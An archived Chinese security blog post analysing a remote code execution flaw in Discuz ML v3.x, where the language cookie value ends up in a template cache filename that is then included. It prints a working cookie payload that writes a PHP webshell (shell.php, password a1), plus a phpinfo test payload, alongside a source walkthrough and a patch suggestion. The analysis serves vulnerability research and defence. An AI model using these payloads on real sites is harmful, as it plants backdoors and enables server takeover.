---
title: Discuz Ml v3.x 代码执行分析 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/discuz-ml-exec-code
published_at: '2019-07-11'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- exec
- code
summary: source/class/discuz/discuzapplication.php 305行，发现是从cookie中拿到language的值。
license: 版权归原作者所有
content_hash: sha256:f3da27fc6198160cefcfdb2fd59eec16506f293989812e37e50fced8244970e1
---

> **原文标题**：Discuz Ml v3.x 代码执行分析 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/discuz-ml-exec-code>
> **发布日期**：2019-07-11 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# Discuz Ml v3.x 代码执行分析

source/class/discuz/discuzapplication.php 305行，发现是从cookie中拿到language的值。

Y4er2019年7月11日2 分钟阅读

[#exec](/tags/exec/)[#code](/tags/code/)

文章目录

[exp](#exp)[定位漏洞位置](#定位漏洞位置)[修复建议](#修复建议)[写在文后](#写在文后)

昨天晚上Discuz Ml爆出了漏洞，今天来分析一波。

## exp

修改Cookie中的xxxx_language字段为以下内容即可

```php
%27.+file_put_contents%28%27shell.php%27%2Curldecode%28%27%253c%253fphp+%2520eval%28%2524_%2547%2545%2554%255b%2522a1%2522%255d%29%253b%253f%253e%27%29%29.%27
```

访问网站首页则会在根目录下生成木马文件,shell.php 密码为a1

![20190711205534.png](./images/01.webp)

## 定位漏洞位置

解码exp

```
'.+file_put_contents('shell.php',urldecode('<?php+ eval($_GET["a1"]);?>')).'
```

修改exp为`_language=1.1.1;`使其报错。

![20190711210101.png](./images/02.webp)

定位到653行

![20190711211456.png](./images/03.webp)

关键代码644行

```php
$cachefile = './data/template/'.DISCUZ_LANG.'_'.(defined('STYLEID') ? STYLEID.'_' : '_').$templateid.'_'.str_replace('/', '_', $file).'.tpl.php';
```

`cachefile`变量是缓存文件，将其写入到`/data/template/`目录下，并且由`DISCUZ_LANG`拼接，追踪下`DISCUZ_LANG`的值
2088-2096行

```php
global $_G;
if($_G['config']['output']['language'] == 'zh_cn') {
return 'SC_UTF8';
} elseif ($_G['config']['output']['language'] == 'zh_tw') {
return 'TC_UTF8';
} else {
//vot !!!! ToDo: Check this for other languages !!!!!!!!!!!!!!!!!!!!!
/*vot*/			return strtoupper(DISCUZ_LANG) . '_UTF8';
}
```

可以看到`$_G['config']['output']['language']`作为`DISCUZ_LANG`的值

全局搜索`['language']`

source/class/discuz/discuz_application.php 305行，发现是从cookie中拿到language的值

![20190711212635.png](./images/04.webp)

那么到这里整个漏洞的流程就很明显了，cookie中`language`参数可控导致`DISCUZ_LANG`可控，从而导致`cachefile`的文件名可被注入代码，最终`include_once`包含一下导致了造成代码执行。

phpinfo验证

`Ov1T_2132_language='.phpinfo().';`

![20190711214222.png](./images/05.webp)

## 修复建议

截止到本文发布之前，补丁还没有出来。

建议修改source/function/function_core.php 644行为

```php
/*vot*/	$cachefile = './data/template/'.'sc'.'_'.(defined('STYLEID') ? STYLEID.'_' : '_').$templateid.'_'.str_replace('/', '_', $file).'.tpl.php';
```

删除可控变量

## 写在文后

其实从漏洞点的注释上来看就知道这是一个未完成的部分，毕竟还是`TODO`，开发人员得背锅。不过我怎么没有这种好运气呢，呜呜呜😭

[← 上一篇**Scms Blind Injection**](/posts/scms-blind-injection/)

[下一篇 →**Nginx URL Rewrite**](/posts/nginx-rewrite/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2019年4月10日5 分钟阅读

## [代码执行/命令执行总结](/posts/code-exec/)

如果 assertion 是字符串，它将会被 assert() 当做 PHP 代码来执行。

[#code](/tags/code/)[#exec](/tags/exec/)

[→](/posts/code-exec/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2019年9月28日4 分钟阅读

## [Metinfo7 后台注入及一些tips](/posts/metinfo7-sql-tips/)

跟汤姆表哥再搞创宇的年度任务🤒，昨天发了metinfo6.2.0的组合拳，今天看了看官网有最新版的7.0，就下下来看了看，发现两枚注入，而且昨天的组合拳虽然增加了后缀校验，绕不过去了，呜呜呜。

[#code](/tags/code/)

[→](/posts/metinfo7-sql-tips/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2019年8月22日4 分钟阅读

## [Laravel v5.8.x Pop Chain](/posts/laravel58-pop-chain/)

在@mochazz师傅的博客里看到了Laravel的反序列化pop链，记录一下。

[#code](/tags/code/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

[→](/posts/laravel58-pop-chain/)
